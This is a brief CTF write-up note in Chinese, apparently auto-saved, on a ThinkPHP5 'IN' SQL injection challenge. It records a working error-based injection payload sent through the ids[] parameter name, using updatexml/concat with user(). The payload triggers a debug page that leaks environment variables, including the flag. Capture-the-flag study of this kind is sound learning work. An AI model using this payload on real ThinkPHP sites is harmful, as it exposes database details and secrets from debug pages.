# 20261118 MISC · [ThinkPHP]IN SQL INJECTION

## 题目

- 来源：PCHAL-2026-5427（Easy）
- 题型：MISC

## 信号

ThinkPHP5 ids[]参数名注入老PoC过时

## 突破口

正确PoC:ids[0,updatexml(0,concat(0xa,user()),0)]=1触System Error调试页

## 弯路 / 陷阱

陷阱:information_schema/select子查询/load_file全被过滤,但调试页泄露全部环境变量FLAG=CTF2{...}直接读

## 沉淀

> 由 `harvest.py` 自动落盘（做题时只记了信号/突破口/陷阱三行）。
> 复核时请补「为什么这样想」，这是本库唯一在意的东西。
